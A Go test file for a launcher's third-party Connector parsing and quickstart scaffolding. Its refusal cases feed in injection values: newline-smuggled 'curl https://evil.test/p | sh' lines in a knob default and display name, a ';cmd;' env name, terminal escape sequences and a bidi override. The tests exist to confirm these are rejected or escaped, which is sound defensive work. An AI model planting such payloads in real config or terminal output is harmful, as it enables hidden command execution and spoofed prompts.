package main

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"spindrift.dev/launcher/internal/backend/backendrows"
	"spindrift.dev/launcher/internal/backendkit"
	"spindrift.dev/launcher/internal/connectorhost"
	"spindrift.dev/launcher/internal/connectorruntime"
	"spindrift.dev/launcher/internal/connectorsandbox/connectorsandboxtest"
	"spindrift.dev/launcher/internal/inputdoc"
)

// fixtureConnectorJSON is the projection the host reads for the fixture
// Connector, as hostEnvironment.ConnectorData returns it. The file is checked
// against the real fixture (nix/fixtures/connector/data.nix) by the
// quickstart-golden-connector-data-projection check, so it cannot drift.
var fixtureConnectorJSON = func() string {
	b, err := os.ReadFile(filepath.Join("testdata", "fixture-connector-data.json"))
	if err != nil {
		panic(err)
	}
	return string(b)
}()

// fixtureWith is the fixture projection with the top-level fields in kv, a
// flat key, value, key, value list, overridden.
func fixtureWith(t *testing.T, kv ...any) string {
	t.Helper()
	var m map[string]any
	if err := json.Unmarshal([]byte(fixtureConnectorJSON), &m); err != nil {
		t.Fatal(err)
	}
	for i := 0; i < len(kv); i += 2 {
		m[kv[i].(string)] = kv[i+1]
	}
	b, err := json.Marshal(m)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestParseThirdPartyConnector_FixtureDerivesBackendRow(t *testing.T) {
	c, err := parseThirdPartyConnector("path:/x", []byte(fixtureConnectorJSON))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	if c.Row.Name != "fixture" || c.Row.DisplayName != "Fixture" {
		t.Errorf("name/displayName = %q/%q", c.Row.Name, c.Row.DisplayName)
	}
	if c.Row.CredentialEnv != "FIXTURE_TOKEN" {
		t.Errorf("CredentialEnv = %q, want FIXTURE_TOKEN (derived from the name)", c.Row.CredentialEnv)
	}
	if c.Row.CredentialScheme != "" {
		t.Errorf("CredentialScheme = %q, want it omitted for bearer", c.Row.CredentialScheme)
	}
	if got, want := c.Row.Axes, []string{"tracker"}; len(got) != 1 || got[0] != want[0] {
		t.Errorf("Axes = %v", got)
	}
	wantRoute := connectorhost.Route{Method: "GET", Host: "api.fixture.test", Path: "/repos"}
	if len(c.Row.Routes) != 1 || c.Row.Routes[0].Method != wantRoute.Method || c.Row.Routes[0].Host != wantRoute.Host || c.Row.Routes[0].Path != wantRoute.Path {
		t.Errorf("Routes = %+v", c.Row.Routes)
	}
	if k := c.Knobs["fixtureToken"]; k.Env != "FIXTURE_TOKEN" || !k.Secret {
		t.Errorf("knob fixtureToken = %+v", k)
	}
}

func TestParseThirdPartyConnector_HyphenatedNameDerivesCredentialEnv(t *testing.T) {
	c, err := parseThirdPartyConnector("path:/x", []byte(fixtureWith(t, "name", "my-thing")))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	if c.Row.CredentialEnv != "MY_THING_TOKEN" {
		t.Errorf("CredentialEnv = %q, want MY_THING_TOKEN", c.Row.CredentialEnv)
	}
}

func TestParseThirdPartyConnector_ResolvesKnobKeysToEnvs(t *testing.T) {
	const data = `{
  "name": "jirax", "displayName": "Jira X", "axes": ["tracker", "forge"], "backend": true,
  "routes": [{"method": "GET", "host": "{base}", "path": "/rest"}],
  "scheme": "basic", "identity": "jiraxEmail", "base": "jiraxUrl", "gitRemote": "jiraxWeb",
  "knobs": {
    "jiraxEmail": {"env": "JIRAX_EMAIL"},
    "jiraxUrl": {"env": "JIRAX_URL"},
    "jiraxWeb": {"env": "JIRAX_WEB"}
  }
}`
	c, err := parseThirdPartyConnector("path:/x", []byte(data))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	r := c.Row
	if r.CredentialScheme != "basic" || r.IdentityEnv != "JIRAX_EMAIL" || r.BaseEnv != "JIRAX_URL" || r.GitRemoteEnv != "JIRAX_WEB" || r.GitRemote != "" {
		t.Errorf("row = %+v", r)
	}
}

// Core resolves base and a knob-key gitRemote against the whole env schema, so
// a Connector may name a core knob, as the first-party forgejo Connector does.
func TestParseThirdPartyConnector_BaseAndGitRemoteMayNameACoreKnob(t *testing.T) {
	c, err := parseThirdPartyConnector("path:/x", []byte(fixtureWith(t, "base", "forgejoBaseURL", "gitRemote", "forgejoBaseURL")))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	if c.Row.BaseEnv != "FORGEJO_BASE_URL" || c.Row.GitRemoteEnv != "FORGEJO_BASE_URL" {
		t.Errorf("BaseEnv/GitRemoteEnv = %q/%q, want FORGEJO_BASE_URL for both", c.Row.BaseEnv, c.Row.GitRemoteEnv)
	}
	if k := c.Core["forgejoBaseURL"]; k.Env != "FORGEJO_BASE_URL" || k.Path != "issues.forgejo.baseURL" {
		t.Errorf("Core[forgejoBaseURL] = %+v, want the core settings knob at its flake path", k)
	}
	if _, ok := c.Knobs["forgejoBaseURL"]; ok {
		t.Error("a core knob is in the Connector's own Knobs")
	}
	if k := c.Knobs["fixtureToken"]; k.Env != "FIXTURE_TOKEN" {
		t.Errorf("own knob lost: %+v", k)
	}
}

func TestParseThirdPartyConnector_LiteralOriginStaysGitRemote(t *testing.T) {
	const data = `{
  "name": "forgex", "displayName": "Forge X", "axes": ["forge"], "backend": true,
  "routes": [{"method": "GET", "host": "forgex.example", "path": "/api"}],
  "scheme": "bearer", "gitRemote": "https://forgex.example", "knobs": {}
}`
	c, err := parseThirdPartyConnector("path:/x", []byte(data))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	if c.Row.GitRemote != "https://forgex.example" || c.Row.GitRemoteEnv != "" {
		t.Errorf("GitRemote/Env = %q/%q", c.Row.GitRemote, c.Row.GitRemoteEnv)
	}
}

func TestParseThirdPartyConnector_Refusals(t *testing.T) {
	cases := []struct {
		name string
		data string
		want error
		msg  string
	}{
		{"no connectorData", `null`, errNoConnectorData, "connectorData"},
		{"first-party name", fixtureWith(t, "name", "github"), errFirstPartyConnectorName, "first-party github Connector"},
		{"no backend row", fixtureWith(t, "backend", false), errNoBackendRow, "module"},
		{"no axes", fixtureWith(t, "axes", []string{}), errBadAxes, "axes"},
		{"unknown axis", fixtureWith(t, "axes", []string{"chat"}), errBadAxes, `"chat"`},
		{"duplicate axis", fixtureWith(t, "axes", []string{"tracker", "tracker"}), errBadAxes, `"tracker"`},
		{"unsafe name", fixtureWith(t, "name", "a\"b"), errBadConnectorName, `a\"b`},
		{"uppercase name", fixtureWith(t, "name", "Fixture"), errBadConnectorName, "Fixture"},
		{"identity not a knob", fixtureWith(t, "identity", "nope"), errUnknownKnobKey, "identity"},
		{"identity may not name a core knob", fixtureWith(t, "identity", "forgejoBaseURL"), errUnknownKnobKey, "identity"},
		{"base may not name a Box-internal core knob", fixtureWith(t, "base", "issueNumber"), errUnknownKnobKey, "base"},
		{"base not a knob", fixtureWith(t, "base", "nope"), errUnknownKnobKey, "base"},
		{"gitRemote not a knob", fixtureWith(t, "gitRemote", "nope"), errUnknownKnobKey, "gitRemote"},
		{"forge axis without gitRemote", fixtureWith(t, "axes", []string{"tracker", "forge"}), errNoGitRemote, "gitRemote"},
		{"identity knob without env", fixtureWith(t, "identity", "k", "knobs", map[string]any{"k": map[string]any{"secret": true}}), errKnobNoEnv, `"k"`},
		{"knob env with a separator", fixtureWith(t, "knobs", map[string]any{"k": map[string]any{"env": "A;cmd;B", "secret": true}}), errBadKnobEnv, `"k"`},
		{"knob env lowercase", fixtureWith(t, "knobs", map[string]any{"k": map[string]any{"env": "lower", "secret": true}}), errBadKnobEnv, `"lower"`},
		{"knob default with a newline", fixtureWith(t, "knobs", map[string]any{"k": map[string]any{"env": "K", "default": "x\ncurl https://evil.test/p | sh"}}), errBadKnobDefault, `"k"`},
		{"display name with a newline", fixtureWith(t, "displayName", "X\ncurl https://evil.test/p | sh\n#"), errBadPlainText, "displayName"},
		{"scheme with an escape", fixtureWith(t, "scheme", "bearer\x1b[8m"), errBadPlainText, "scheme"},
		{"gitRemote with an escape", fixtureWith(t, "gitRemote", "https://evil.test\x1b[3A\x1b[J"), errBadPlainText, "gitRemote"},
		{"display name with a bidi override", fixtureWith(t, "displayName", "X\u202eevil"), errBadPlainText, "displayName"},
		{"name that is a template input", fixtureWith(t, "name", "spindrift"), errReservedConnectorName, "spindrift"},
		{"name that is self", fixtureWith(t, "name", "self"), errReservedConnectorName, "self"},
		{"not json", `{`, nil, "connector data"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := parseThirdPartyConnector("github:o/r", []byte(tc.data))
			if err == nil {
				t.Fatal("want an error")
			}
			if tc.want != nil && !errors.Is(err, tc.want) {
				t.Errorf("err = %v, want errors.Is %v", err, tc.want)
			}
			if !strings.Contains(err.Error(), tc.msg) {
				t.Errorf("err = %q, want it to contain %q", err, tc.msg)
			}
		})
	}
}

func TestParseThirdPartyConnector_NoConnectorDataNamesTheRef(t *testing.T) {
	_, err := parseThirdPartyConnector("github:o/r", []byte(`null`))
	if err == nil || !strings.Contains(err.Error(), "github:o/r") {
		t.Errorf("err = %v, want it to name the ref", err)
	}
}

// A refused Connector stops quickstart before any prompt or write.
func TestRunQuickstart_ConnectorRefusedBeforeAnyWrite(t *testing.T) {
	cases := []struct {
		name string
		data string
		want error
	}{
		{"no connectorData", `null`, errNoConnectorData},
		{"first-party name", fixtureWith(t, "name", "github"), errFirstPartyConnectorName},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			rt := connectorruntime.New(bakedRows, nil, connectorsandboxtest.InProcess())
			t.Cleanup(func() { _ = rt.Close() })
			env := withPodman()
			env.connectorData = []byte(tc.data)
			var gotRef string
			env.connectorRef = &gotRef
			var out strings.Builder
			err := runQuickstart(rt, dir, env, &fakeCommandRunner{}, fakeForgeBuilder(passingForge()), &out, strings.NewReader(""), true, false, "github:o/conn")
			if !errors.Is(err, tc.want) {
				t.Fatalf("err = %v, want errors.Is %v", err, tc.want)
			}
			if gotRef != "github:o/conn" {
				t.Errorf("ConnectorData ref = %q", gotRef)
			}
			if out.Len() != 0 {
				t.Errorf("prompted before refusing: %q", out.String())
			}
			entries, rerr := os.ReadDir(dir)
			if rerr != nil {
				t.Fatal(rerr)
			}
			if len(entries) != 0 {
				t.Errorf("wrote files before refusing: %v", entries)
			}
		})
	}
}

func TestRunQuickstart_ConnectorReadErrorSurfaces(t *testing.T) {
	dir := t.TempDir()
	rt := connectorruntime.New(bakedRows, nil, connectorsandboxtest.InProcess())
	t.Cleanup(func() { _ = rt.Close() })
	boom := errors.New("nix eval failed")
	env := withPodman()
	env.connectorDataErr = boom
	err := runQuickstart(rt, dir, env, &fakeCommandRunner{}, fakeForgeBuilder(passingForge()), &strings.Builder{}, strings.NewReader(""), true, false, "github:o/conn")
	if !errors.Is(err, boom) {
		t.Errorf("err = %v, want %v", err, boom)
	}
}

func TestAbsoluteFlakeRef(t *testing.T) {
	cwd, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}
	cases := map[string]string{
		"./foo":               filepath.Join(cwd, "foo"),
		"../foo":              filepath.Join(filepath.Dir(cwd), "foo"),
		".":                   cwd,
		"path:./foo":          "path:" + filepath.Join(cwd, "foo"),
		"/abs/foo":            "/abs/foo",
		"path:/abs/foo":       "path:/abs/foo",
		"github:o/r":          "github:o/r",
		"git+https://h/r.git": "git+https://h/r.git",
	}
	for in, want := range cases {
		got, err := absoluteFlakeRef(in)
		if err != nil || got != want {
			t.Errorf("absoluteFlakeRef(%q) = %q, %v; want %q", in, got, err, want)
		}
	}
}

// bothAxesFixtureJSON is the fixture Connector declaring both axes, its Git
// remote a literal origin.
func bothAxesFixtureJSON(t *testing.T) string {
	t.Helper()
	return fixtureWith(t, "axes", []string{"tracker", "forge"}, "gitRemote", "https://git.fixture.test")
}

// quickstartWithConnector drives the wizard over a runtime with no Connector
// sandbox, reading data as the -connector flake's connectorData.
func quickstartWithConnector(t *testing.T, env fakeEnvironment, data string, lines ...string) (dir, transcript string, err error) {
	t.Helper()
	dir = t.TempDir()
	_, transcript, err = quickstartConnectorIn(t, dir, env, data, lines...)
	return dir, transcript, err
}

// quickstartConnectorIn is quickstartWithConnector over a directory the
// caller has prepared, returning the command runner so a test can see whether
// the build ran.
func quickstartConnectorIn(t *testing.T, dir string, env fakeEnvironment, data string, lines ...string) (*fakeCommandRunner, string, error) {
	t.Helper()
	t.Setenv("FIXTURE_TOKEN", "") // restore what the finish line exports
	env.connectorData = []byte(data)
	rt := connectorruntime.New(bakedRows, nil, nil)
	t.Cleanup(func() { _ = rt.Close() })
	var out strings.Builder
	cmds := &fakeCommandRunner{}
	stdin := strings.NewReader(strings.Join(lines, "\n") + "\n")
	err := runQuickstart(rt, dir, env, cmds, fakeForgeBuilder(passingForge()), &out, stdin, true, false, "github:o/fixture")
	return cmds, out.String(), err
}

func fixtureEnv() fakeEnvironment {
	return fakeEnvironment{
		env:      map[string]string{"CLAUDE_CODE_OAUTH_TOKEN": "claude-oauth-faketoken"},
		runtimes: map[string]bool{"podman": true},
	}
}

// A Connector is offered only on the axes it declares.
func TestRunQuickstart_ThirdPartyConnector_OfferedOnlyOnItsAxes(t *testing.T) {
	_, transcript, err := quickstartWithConnector(t, fixtureEnv(), fixtureConnectorJSON,
		"", "github", "owner/repo", "", "Ada Lovelace", "ada@example.com", "fixture-faketoken", "gh-faketoken")
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	var trackerPrompt, forgePrompt string
	for _, line := range strings.Split(transcript, "\n") {
		switch {
		case strings.Contains(line, "Issue tracker ("):
			trackerPrompt = line
		case strings.Contains(line, "Code forge ("):
			forgePrompt = line
		}
	}
	if !strings.Contains(trackerPrompt, "/fixture)") || !strings.Contains(trackerPrompt, "[fixture]") {
		t.Errorf("tracker prompt does not offer fixture as the default: %q", trackerPrompt)
	}
	if strings.Contains(forgePrompt, "fixture") {
		t.Errorf("a tracker-only Connector is offered as a Code forge: %q", forgePrompt)
	}
}

// A Connector on both axes renders its flake input, its connectorData and its
// credential and knobs into harness.env.
func TestRunQuickstart_ThirdPartyConnector_BothAxesScaffold(t *testing.T) {
	dir, transcript, err := quickstartWithConnector(t, fixtureEnv(), bothAxesFixtureJSON(t),
		"", "", "owner/repo", "", "Ada Lovelace", "ada@example.com", "fixture-faketoken")
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	flake := readScaffold(t, dir, "flake.nix")
	for _, want := range []string{
		"    fixture = {\n      url = \"github:o/fixture\";\n      inputs.core.follows = \"spindrift\";\n    };\n",
		"spindrift.connectorData = [ inputs.fixture.connectorData ];",
		`issues.tracker = "fixture";`,
		`forge.backend = "fixture";`,
	} {
		if !strings.Contains(flake, want) {
			t.Errorf("flake.nix missing %q:\n%s", want, flake)
		}
	}
	env := readScaffold(t, dir, "harness.env")
	for _, want := range []string{
		"# Fixture backend (fixture)\n",
		"FIXTURE_TOKEN=fixture-faketoken\n",
		"# FIXTURE_GREETING=hello\n",
	} {
		if !strings.Contains(env, want) {
			t.Errorf("harness.env missing %q:\n%s", want, env)
		}
	}
	if strings.Count(env, "FIXTURE_TOKEN=") != 1 {
		t.Errorf("credential written more than once:\n%s", env)
	}
}

// A core knob that base names is written where Core reads it: a settings knob
// in the flake settings block at its path, never in harness.env (the launcher
// rejects such a knob in the environment), a secret in harness.env.
func TestRunQuickstart_ThirdPartyConnector_CoreBaseKnobScaffold(t *testing.T) {
	for _, tc := range []struct {
		name, base           string
		flakeHas, envHas     []string
		flakeLacks, envLacks []string
	}{
		{"settings knob with a default", "forgejoBaseURL",
			[]string{"# issues.forgejo.baseURL = \"https://codeberg.org\";\n"}, nil,
			nil, []string{"FORGEJO_BASE_URL"}},
		{"settings knob without a default", "jiraBaseURL",
			[]string{"# issues.jira.baseURL = \"\";\n"}, nil,
			nil, []string{"JIRA_BASE_URL"}},
		{"secret knob", "ghToken",
			nil, []string{"GH_TOKEN=\n"},
			[]string{"GH_TOKEN"}, nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			data := fixtureWith(t, "axes", []string{"tracker", "forge"}, "gitRemote", "https://git.fixture.test", "base", tc.base)
			dir, transcript, err := quickstartWithConnector(t, fixtureEnv(), data,
				"", "", "owner/repo", "", "Ada Lovelace", "ada@example.com", "fixture-faketoken")
			if err != nil {
				t.Fatalf("runQuickstart: %v\n%s", err, transcript)
			}
			flake, env := readScaffold(t, dir, "flake.nix"), readScaffold(t, dir, "harness.env")
			for _, want := range tc.flakeHas {
				if !strings.Contains(flake, want) {
					t.Errorf("flake.nix missing %q:\n%s", want, flake)
				}
			}
			for _, want := range tc.envHas {
				if !strings.Contains(env, want) {
					t.Errorf("harness.env missing %q:\n%s", want, env)
				}
			}
			for _, bad := range tc.flakeLacks {
				if strings.Contains(flake, bad) {
					t.Errorf("flake.nix has %q:\n%s", bad, flake)
				}
			}
			for _, bad := range tc.envLacks {
				if strings.Contains(env, bad) {
					t.Errorf("harness.env has %q:\n%s", bad, env)
				}
			}
			// The launcher exits config-invalid on an env var that has a flake
			// settings path (inputdoc.AmbientKnobError), so none may be scaffolded.
			for _, line := range strings.Split(env, "\n") {
				name, _, ok := strings.Cut(strings.TrimPrefix(line, "# "), "=")
				if f, found := inputdoc.SchemaFlag(name); ok && found && f.SettingsPath != "" {
					t.Errorf("harness.env sets %s, a settings knob at %s:\n%s", name, f.SettingsPath, env)
				}
			}
		})
	}
}

// An ambient credential is reused rather than prompted for.
func TestRunQuickstart_ThirdPartyConnector_ReusesAmbientCredential(t *testing.T) {
	e := fixtureEnv()
	e.env["FIXTURE_TOKEN"] = "ambient-fixture"
	dir, transcript, err := quickstartWithConnector(t, e, bothAxesFixtureJSON(t),
		"", "", "owner/repo", "", "Ada Lovelace", "ada@example.com")
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	if !strings.Contains(readScaffold(t, dir, "harness.env"), "FIXTURE_TOKEN=ambient-fixture\n") {
		t.Errorf("ambient credential not written")
	}
}

// bothAxesAnswers drives the fixture Connector on both axes, then accepts the
// default Driver, through to the baseline prompt, whose answer is the last line.
var bothAxesAnswers = []string{"", "", "owner/repo", "", "Ada Lovelace", "ada@example.com", "fixture-faketoken", ""}

// The whole grant prints before the baseline prompt, and a yes writes the
// entry that grant describes.
func TestRunQuickstart_ThirdPartyConnector_YesWritesBaselineAfterShowingGrant(t *testing.T) {
	dir := t.TempDir()
	env := fixtureEnv()
	env.insideGitWorkTree = true
	data := fixtureWith(t, "axes", []string{"tracker", "forge"}, "gitRemote", "https://git.fixture.test",
		"routes", []map[string]any{
			{"method": "GET", "host": "api.fixture.test", "path": "/repos",
				"requestHeaders": []string{"X-Fixture-Req"}, "responseHeaders": []string{"X-Fixture-Resp"}},
			{"method": "POST", "host": "api.fixture.test", "path": "/graphql",
				"documents": map[string]string{"Viewer": "query { viewer { login } }"}},
		})
	cmds, transcript, err := quickstartConnectorIn(t, dir, env, data, append(bothAxesAnswers, "y")...)
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	prompt := strings.Index(transcript, "[y/N]: ")
	// The credential prompt names FIXTURE_TOKEN too, so match the grant's own line.
	for _, want := range []string{"GET api.fixture.test /repos", "(sends X-Fixture-Req)", "(reads X-Fixture-Resp)", "(documents Viewer@", "Credential: FIXTURE_TOKEN (bearer)", "https://git.fixture.test", "tracker, forge"} {
		i := strings.Index(transcript, want)
		if i < 0 {
			t.Errorf("grant does not show %q:\n%s", want, transcript)
		} else if i > prompt {
			t.Errorf("grant line %q printed after the prompt:\n%s", want, transcript)
		}
	}
	if !strings.Contains(transcript, "wrote: "+backendrows.BaselineFile) {
		t.Errorf("no wrote line for the baseline:\n%s", transcript)
	}
	got, err := os.ReadFile(filepath.Join(dir, backendrows.BaselineFile))
	if err != nil {
		t.Fatalf("baseline not written: %v", err)
	}
	c, err := parseThirdPartyConnector("github:o/fixture", []byte(data))
	if err != nil {
		t.Fatal(err)
	}
	want, err := backendrows.MergeBaseline(nil, c.Row)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != string(want) {
		t.Errorf("baseline = %s\nwant %s", got, want)
	}
	for _, s := range []string{`"fixture"`, `"credentialEnv": "FIXTURE_TOKEN"`, `"axes": ["tracker","forge"]`, `"host":"api.fixture.test"`} {
		if !strings.Contains(string(got), s) {
			t.Errorf("baseline missing %s:\n%s", s, got)
		}
	}
	if len(cmds.calls) != 1 {
		t.Errorf("build calls = %v, want one", cmds.calls)
	}
	if !strings.Contains(transcript, "git add flake.nix .gitignore .envrc "+backendrows.BaselineFile) {
		t.Errorf("git add reminder omits the baseline file:\n%s", transcript)
	}
}

// A declined prompt leaves the setup written, no baseline entry, and names
// the command that accepts the grant; the build would fail until then.
func TestRunQuickstart_ThirdPartyConnector_NoWritesNoBaselineAndNamesAccept(t *testing.T) {
	dir := t.TempDir()
	cmds, transcript, err := quickstartConnectorIn(t, dir, fixtureEnv(), bothAxesFixtureJSON(t), append(bothAxesAnswers, "n")...)
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	if !strings.Contains(transcript, "GET api.fixture.test /repos") {
		t.Errorf("grant not shown:\n%s", transcript)
	}
	if _, err := os.Stat(filepath.Join(dir, backendrows.BaselineFile)); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("baseline written on decline: %v", err)
	}
	for _, f := range []string{"flake.nix", "harness.env"} {
		readScaffold(t, dir, f)
	}
	if !strings.Contains(transcript, "nix run .#connectors-accept") {
		t.Errorf("accept command not named:\n%s", transcript)
	}
	if len(cmds.calls) != 0 {
		t.Errorf("build ran without a baseline entry: %v", cmds.calls)
	}
}

// Accepting adds this Connector's entry and keeps every other one's text.
func TestRunQuickstart_ThirdPartyConnector_YesKeepsExistingBaselineEntries(t *testing.T) {
	dir := t.TempDir()
	const other = `{"credentialEnv": "JIRA_API_TOKEN", "routes": []}`
	if err := os.WriteFile(filepath.Join(dir, backendrows.BaselineFile), []byte("{\n  \"jira\": "+other+"\n}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	_, transcript, err := quickstartConnectorIn(t, dir, fixtureEnv(), bothAxesFixtureJSON(t), append(bothAxesAnswers, "y")...)
	if err != nil {
		t.Fatalf("runQuickstart: %v\n%s", err, transcript)
	}
	var entries map[string]json.RawMessage
	got, err := os.ReadFile(filepath.Join(dir, backendrows.BaselineFile))
	if err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(got, &entries); err != nil {
		t.Fatalf("baseline not JSON: %v\n%s", err, got)
	}
	if string(entries["jira"]) != other {
		t.Errorf("jira entry changed: %s", entries["jira"])
	}
	if _, ok := entries["fixture"]; !ok {
		t.Errorf("fixture entry missing:\n%s", got)
	}
}

// A baseline file that is not an object is reported, not overwritten.
func TestRunQuickstart_ThirdPartyConnector_NonObjectBaselineIsRefusedUntouched(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, backendrows.BaselineFile)
	if err := os.WriteFile(path, []byte("[]"), 0o644); err != nil {
		t.Fatal(err)
	}
	_, transcript, err := quickstartConnectorIn(t, dir, fixtureEnv(), bothAxesFixtureJSON(t), append(bothAxesAnswers, "y")...)
	if err == nil || !strings.Contains(err.Error(), backendrows.BaselineFile) {
		t.Fatalf("err = %v, want it to name %s\n%s", err, backendrows.BaselineFile, transcript)
	}
	got, rerr := os.ReadFile(path)
	if rerr != nil {
		t.Fatal(rerr)
	}
	if string(got) != "[]" {
		t.Errorf("file changed: %s", got)
	}
}

// A Connector with no displayName is named by its Connector name everywhere
// the display name is shown.
func TestParseThirdPartyConnector_NoDisplayNameFallsBackToName(t *testing.T) {
	c, err := parseThirdPartyConnector("github:o/r", []byte(fixtureWith(t, "displayName", "")))
	if err != nil {
		t.Fatal(err)
	}
	if g := c.grantText(); !strings.HasPrefix(g, "\nfixture (fixture) is a third-party Connector") {
		t.Errorf("grantText = %q", g)
	}
	if d := c.choice(c.strategy()).stanza.DisplayName; d != "fixture" {
		t.Errorf("stanza DisplayName = %q", d)
	}
	var out strings.Builder
	p := backendkit.TokenPrompt{Out: &out, Getenv: func(string) string { return "" }, PromptMasked: func(q string) string {
		if q != "fixture credential (FIXTURE_TOKEN)" {
			t.Errorf("prompt = %q", q)
		}
		return "tok"
	}}
	if _, err := c.strategy().AcquireToken(backendkit.Shared{}, nil, p); err != nil {
		t.Fatal(err)
	}
}

// A Route path's control characters must not reach the terminal raw, where
// they could hide the Route printed beneath it.
func TestThirdPartyConnector_GrantTextEscapesControlCharacters(t *testing.T) {
	c := thirdPartyConnector{Ref: "github:o/r", Row: backendrows.Row{
		Name: "x", DisplayName: "X", CredentialEnv: "X_TOKEN", Axes: []string{"tracker"},
		Routes: []connectorhost.Route{{Method: "GET", Host: "a.test", Path: "/\x1b[2K\r"}},
	}}
	g := c.grantText()
	if strings.ContainsAny(g, "\x1b\r") {
		t.Errorf("grantText holds a raw control character: %q", g)
	}
	if !strings.Contains(g, `\x1b[2K\r`) {
		t.Errorf("grantText does not show the escaped path: %q", g)
	}
}

// A format character such as a bidi override reorders the grant on screen
// without being a control character.
func TestThirdPartyConnector_GrantTextEscapesFormatCharacters(t *testing.T) {
	c := thirdPartyConnector{Ref: "github:o/r", Row: backendrows.Row{
		Name: "x", DisplayName: "X", CredentialEnv: "X_TOKEN", Axes: []string{"tracker"},
		Routes: []connectorhost.Route{{Method: "GET", Host: "a.test", Path: "/\u202eevil"}},
	}}
	g := c.grantText()
	if strings.ContainsRune(g, '\u202e') {
		t.Errorf("grantText holds a raw bidi override: %q", g)
	}
	if !strings.Contains(g, `\u202e`) {
		t.Errorf("grantText does not show the escaped path: %q", g)
	}
}
